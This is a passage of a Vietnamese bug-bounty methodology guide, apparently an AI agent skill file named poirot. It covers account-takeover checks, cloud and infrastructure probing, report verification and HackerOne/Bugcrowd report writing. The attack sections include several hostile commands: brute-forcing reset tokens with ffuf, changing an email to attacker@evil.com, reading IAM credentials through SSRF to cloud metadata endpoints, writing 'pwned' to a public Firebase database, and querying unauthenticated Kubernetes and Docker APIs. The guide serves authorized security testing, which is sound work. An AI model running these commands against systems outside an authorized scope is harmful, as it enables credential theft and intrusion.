Đối chiếu trang sau khi mở link reset có tải tài nguyên ngoài không, referrer policy và token có thật sự được gửi ra không.

### 3. Token yếu/dễ đoán

```bash
# Token ngắn hoặc chỉ số cần đánh giá entropy, thời hạn và rate limit; không chỉ độ dài quyết định dò được.
ffuf -u "https://target.com/reset?token=FUZZ" -w <(seq -w 000000 999999) -fc 404 -t 50
```

Độ dài ngắn chỉ là manh mối; cần tính tập ký tự, entropy, thời hạn và rate limit. Không coi mọi token dưới 16 ký tự hex là tự động dò được.

### 4. Thời hạn và dùng lại token

Xin token, chờ khoảng nguồn gợi ý (2 giờ) rồi đối chiếu thời hạn; xin token 1 rồi token 2 và thử token 1. Việc còn hiệu lực phải so với thiết kế và chuỗi tác động.

### 5. Đổi email không xác thực lại

```bash
PUT /api/user/email
{"new_email": "attacker@evil.com"}
# Thiếu current_password ở đổi email cần đối chiếu phiên/quyền và cơ chế xác nhận; ATO cần chuỗi thực tế.
```

### 6. Liên kết OAuth sai tài khoản

Tài khoản OAuth có email khác có liên kết vào tài khoản đã có mà thiếu xác minh chủ sở hữu không?

### 7. Session fixation

Ghi session ID trước và sau đăng nhập. Nếu không đổi, kiểm tra người tấn công có thể đặt/biết ID của nạn nhân và dùng phiên sau login không; ID không đổi một mình chưa chứng minh chiếm phiên.

## Cloud và hạ tầng

### S3/GCS/Azure Blob

```bash
# Liệt kê bucket S3 public.
aws s3 ls s3://target-bucket-name --no-sign-request

# Thử các tên thường gặp.
for name in target target-backup target-assets target-prod target-staging target-uploads target-data; do
  curl -s -o /dev/null -w "$name: %{http_code}\n" "https://$name.s3.amazonaws.com/"
done
```

### Metadata EC2 qua SSRF

```bash
http://169.254.169.254/latest/meta-data/iam/security-credentials/
# Trả tên role rồi dùng nó cho bước đọc credential theo ví dụ:
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE-NAME
# Phản hồi có thể chứa AccessKeyId/SecretAccessKey/Token; mức độ phụ thuộc quyền và khả năng dùng.

# GCP yêu cầu header Metadata-Flavor: Google trong mô hình metadata tương ứng.
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Azure yêu cầu header Metadata: true theo endpoint tương ứng.
http://169.254.169.254/metadata/instance?api-version=2021-02-01
```

### Quy tắc Firebase công khai

```bash
curl -s "https://TARGET-APP.firebaseio.com/.json"
# Dữ liệu trả về cho thấy có quyền đọc; cần xác định dữ liệu có đáng ra private không.
curl -s -X PUT "https://TARGET-APP.firebaseio.com/test.json" -d '"pwned"'
# Ghi thành công cho thấy quyền ghi; mức Critical cần chứng minh tác động tương ứng.
```

### Trang quản trị mở ra ngoài

```bash
/jenkins       /grafana       /kibana        /elasticsearch
/swagger-ui.html  /api-docs   /phpMyAdmin    /adminer.php
/.env          /config.json   /server-status /actuator/env
```

### Kubernetes/Docker

```bash
# API Kubernetes ở trạng thái chưa xác thực:
curl -sk https://TARGET:6443/api/v1/namespaces/default/pods
# API Docker:
curl -s http://TARGET:2375/containers/json
```

# Giai đoạn 4: Xác minh

## Bộ 7 câu hỏi trước khi viết báo cáo

Theo quy trình nguồn, tất cả phải có câu trả lời đủ rõ; nếu chưa thì dừng việc viết kết luận và xác minh thêm hoặc loại manh mối.

1. Có PoC/request cụ thể chạy được ngay trong môi trường được phép không?
2. Có người dùng/dữ liệu thực sự bị ảnh hưởng, và điều kiện tương tác có hợp lý không?
3. Tác động có cụ thể như mất tiền, PII, ATO, RCE không?
4. Domain/endpoint/tác động có trong scope chính sách không?
5. Đã kiểm tra Hacktivity, changelog và báo cáo công khai để tránh trùng chưa?
6. Có vượt qua danh sách trường hợp bị từ chối, hoặc chuỗi bổ sung đã được chứng minh chưa?
7. Người sàng lọc có đủ thông tin để tái hiện và kết luận đây là lỗi không?

## Bốn cửa rà soát trước khi gửi

### Cửa 0: Lỗi thật, khoảng 30 giây

- [ ] Có request thực tế, không chỉ đọc mã.
- [ ] Scope đã kiểm tra rõ.
- [ ] Tái hiện từ đầu được nhiều hơn một lần.
- [ ] Có response/ảnh/video làm bằng chứng.

### Cửa 1: Tác động, khoảng 2 phút

- [ ] Trả lời được người tấn công làm thêm được gì.
- [ ] Không chỉ nhìn thông tin vốn không nhạy cảm.
- [ ] Xác định được bên bị ảnh hưởng và hậu quả.
- [ ] Không phụ thuộc hành vi nạn nhân khó xảy ra mà chưa nói rõ.

### Cửa 2: Trùng/đã biết, khoảng 5 phút

- [ ] Tìm theo chương trình và tiêu đề tương tự trong Hacktivity.
- [ ] Xem các issue trên GitHub.
- [ ] Đọc khoảng 5 báo cáo mới nhất nếu có.
- [ ] Đối chiếu known issue, changelog và tài liệu công khai.

### Cửa 3: Chất lượng, khoảng 10 phút

- [ ] Tiêu đề có nhóm lỗi, vị trí, tác động.
- [ ] Request tái hiện có thể sao chép dùng lại sau khi thay thông tin phiên phù hợp.
- [ ] Bằng chứng thể hiện tác động, không chỉ HTTP 200.
- [ ] Mức nghiêm trọng phù hợp cách tính CVSS và định nghĩa chương trình.
- [ ] Có đề xuất sửa cụ thể trong 1–2 câu.

## CVSS 3.1 trong tài liệu nguồn

Nguồn đưa một bảng ghi nhớ đơn giản: vector từ physical/local/adjacent/network, quyền từ cao/thấp/không cần, tương tác và ảnh hưởng tới bí mật/toàn vẹn/sẵn sàng. **Không được chọn điểm chỉ bằng tên nhóm lỗi hoặc đọc từng cột như công thức**; phải tính vector đúng cho tình huống.

| Tình huống | Điểm minh họa nguồn ghi | Mức |
|---|---|---|
| IDOR đọc PII | 6.5 | Medium |
| IDOR sửa/xóa | 7.5 | High |
| Vượt xác thực thành admin | 9.8 | Critical |
| XSS lưu trữ | 5.4–8.8 | Trung bình–cao |
| SQLi lấy dữ liệu | 8.6 | High |
| SSRF tới metadata đám mây | 9.1 | Nghiêm trọng |
| Lỗi cạnh tranh dẫn tới chi tiêu hai lần | 7.5 | Cao |
| GraphQL vượt quyền | 8.7 | High |
| JWT dùng thuật toán none | 9.1 | Nghiêm trọng |

# Những trường hợp chưa nên gửi độc lập

Nguồn đặt tiêu đề “luôn bị từ chối”. Hiểu đây là bộ lọc của quy trình, cần đối chiếu chương trình: thiếu header CSP/HSTS hoặc SPF/DKIM/DMARC; introspection đơn thuần; lộ banner không có PoC; clickjacking trang không nhạy cảm; tabnabbing; CSV injection chưa có tác động được chấp nhận; CORS wildcard chưa lấy được dữ liệu; logout CSRF; self-XSS; redirect đơn lẻ; mobile public-client secret; SSRF chỉ DNS; host header chưa nối reset; rate limit form không quan trọng; phiên logout/nhiều phiên chưa có tác động; IP nội bộ, mixed content, cipher yếu, riêng thiếu cờ cookie, link ngoài hỏng, pre-ATO thiếu điều kiện và autocomplete mật khẩu.

N/A làm giảm tỷ lệ báo cáo hợp lệ; Informative được nguồn coi là trung tính. Đừng dùng một nhãn nhóm lỗi thay cho bằng chứng.

## Những chuỗi có thể làm rõ tác động

| Dấu hiệu | Bước phải chứng minh | Tác động |
|---|---|---|
| Open redirect | Lấy OAuth code và sử dụng được | ATO |
| Clickjacking | Hành động nhạy cảm trong PoC | Thao tác tài khoản |
| CORS rộng | Đọc dữ liệu mang phiên từ origin khác | Lộ dữ liệu |
| CSRF | Thay đổi trạng thái nhạy cảm và chuỗi tài khoản | Có thể ATO tùy hành động |
| Không rate limit | Dò OTP thành công | Vượt xác thực/ATO |
| SSRF DNS | Truy cập nội bộ thật | Quyền tiếp cận nội bộ |
| Host header | Đầu độc link reset có tác dụng | ATO |
| Self-XSS | Login CSRF đưa vào luồng nạn nhân | XSS trên nạn nhân nếu chuỗi hoạt động |

# Giai đoạn 5: Viết báo cáo

## Mẫu HackerOne

**Tiêu đề:** [nhóm lỗi] tại [endpoint/tính năng] dẫn tới [tác động].

**Tóm tắt:** 2–3 câu nói lỗi ở đâu, ai có thể khai thác và làm được gì.

**Các bước tái hiện:** đăng nhập tài khoản A nếu cần; gửi request chính xác; chỉ ra phần response chứng minh lỗi; đối chiếu quyền/dữ liệu A đạt được. Ghi rõ tài khoản B và đối tượng thuộc B nếu kiểm tra chéo.

**Tài liệu hỗ trợ:** ảnh/video thể hiện tác động và cặp request/response từ Burp; che bí mật nhưng giữ phần cần tái hiện.

**Tác động:** người tấn công có thể [hành động] dẫn tới [thiệt hại]; định lượng tài khoản/dữ liệu bằng căn cứ đã xác minh.

**Mức độ:** điểm và vector CVSS 3.1 theo điều kiện thật: Attack Vector, Complexity, Privileges, User Interaction và các tác động. Không giữ các giá trị “Network/Low/None/None” của mẫu nếu tình huống không khớp.

## Mẫu Bugcrowd

Ghi **tiêu đề**, **loại lỗi**, **URL/thành phần**, **mức P1/P2/P3/P4**; giải thích nguyên nhân và vị trí; đánh số bước tái hiện; mô tả tác động nghiệp vụ; kết thúc bằng cách sửa cụ thể.

## Văn phong dễ đọc

Mở đầu bằng tác động, dùng câu chủ động như “Tôi thấy…”, giải thích cho lập trình viên bằng một ví dụ cụ thể. Tránh văn giáo trình, lời quảng cáo và câu chung chung. Viết điều mình đã làm/quan sát; phân biệt rõ phần suy luận.

## Công thức tiêu đề

**[Nhóm lỗi] tại [endpoint/tính năng] cho phép [vai trò] thực hiện [tác động] đối với [phạm vi nạn nhân].**

Ví dụ rõ: “IDOR ở `/api/v2/invoices/{id}` cho phép người dùng đọc hóa đơn khách hàng khác”; “Thiếu xác thực tại `POST /api/admin/users` cho phép tạo tài khoản quản trị khi chưa đăng nhập”.

Ví dụ chưa đủ: “Phát hiện IDOR”, “Broken access control”, “Lỗi bảo mật nghiêm trọng” — chưa cho biết vị trí và hậu quả.

## Đoạn tác động đầu tiên

“Người có [mức quyền] có thể [hành động chính xác] bằng [cách thực hiện], dẫn tới [hậu quả]. Điều này cần [điều kiện] và để lại [dấu hiệu/khả năng khôi phục].” Chỉ điền những gì đã xác nhận.

## Checklist 60 giây trước khi gửi

- [ ] Tiêu đề có vị trí, người khai thác, tác động.
- [ ] Câu đầu nói rõ kết quả bằng ngôn ngữ dễ hiểu.
- [ ] Có request, response và cách tái hiện chính xác.
- [ ] Dùng hai tài khoản khi cần chứng minh quyền chéo.
- [ ] Tính và ghi điểm/vector CVSS phù hợp.
- [ ] Cách sửa ngắn, cụ thể.
- [ ] Không sai path/tên tham số.
- [ ] Ngắn gọn; nguồn gợi ý dưới 600 từ, miễn vẫn đủ tái hiện.
- [ ] Mức nghiêm trọng không vượt bằng chứng đã mô tả.

## Trao đổi khi mức độ bị đánh giá khác

| Nhận xét | Cách trả lời dựa vào bằng chứng |
|---|---|
| “Cần đăng nhập” | Nêu có cần tài khoản miễn phí hay vai trò đặc biệt, và quyền ban đầu cụ thể |
| “Tác động hạn chế” | Chỉ rõ N người dùng, loại PII hoặc số tiền với cách xác định |
| “Đã biết” | Nêu đã tìm ở đâu và xin tham chiếu báo cáo/known issue tương ứng |
| “Theo thiết kế” | Đối chiếu tài liệu/quy tắc nghiệp vụ và ranh giới quyền bị vượt |
| “CVSS thấp” | Kiểm tra lại vector rồi bổ sung tác động nghiệp vụ đã chứng minh; không thay điểm bằng khẳng định chung |

# Tài liệu tham khảo

## Báo cáo công khai và nền tảng

- [HackerOne Hacktivity](https://hackerone.com/hacktivity): báo cáo đã công bố.
- [Bugcrowd Crowdstream](https://bugcrowd.com/crowdstream): finding công khai.
- [Bảng xếp hạng Intigriti](https://www.intigriti.com/researcher/leaderboard).

## Học và tra cứu

- [PortSwigger Web Security Academy](https://portswigger.net/web-security): bài học/lab.
- [HackTricks](https://book.hacktricks.xyz): kỹ thuật bảo mật.
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings): bộ mẫu đầu vào kiểm thử.
- [Solodit](https://solodit.cyfrin.io): báo cáo audit Web3; nguồn ghi trên 50K finding.
- [ProjectDiscovery Chaos](https://chaos.projectdiscovery.io): dữ liệu tên miền con.
- [SecLists](https://github.com/danielmiessler/SecLists): các danh sách từ phục vụ kiểm thử.
- [HowToHunt](https://github.com/KathanP19/HowToHunt): hướng dẫn từng bước.
- [DefaultCreds](https://github.com/ihebski/DefaultCreds-cheat-sheet): thông tin đăng nhập mặc định.
- [XSSHunter](https://xsshunter.trufflesecurity.com/): tín hiệu blind XSS.
- [interactsh](https://app.interactsh.com): kênh callback OOB.

# Dùng skill poirot trong môi trường AI

Từ gốc checkout poirot, sao chép skill vào thư mục cấu hình của môi trường bạn sử dụng. Ví dụ với thư mục skill Claude Code:

```bash
mkdir -p ~/.claude/skills/poirot
cp skills/bug-bounty/SKILL.md ~/.claude/skills/poirot/SKILL.md
```

Mở lại môi trường AI và kiểm tra skill đã được nạp. Các đường dẫn script trong skill được gọi từ gốc checkout poirot.
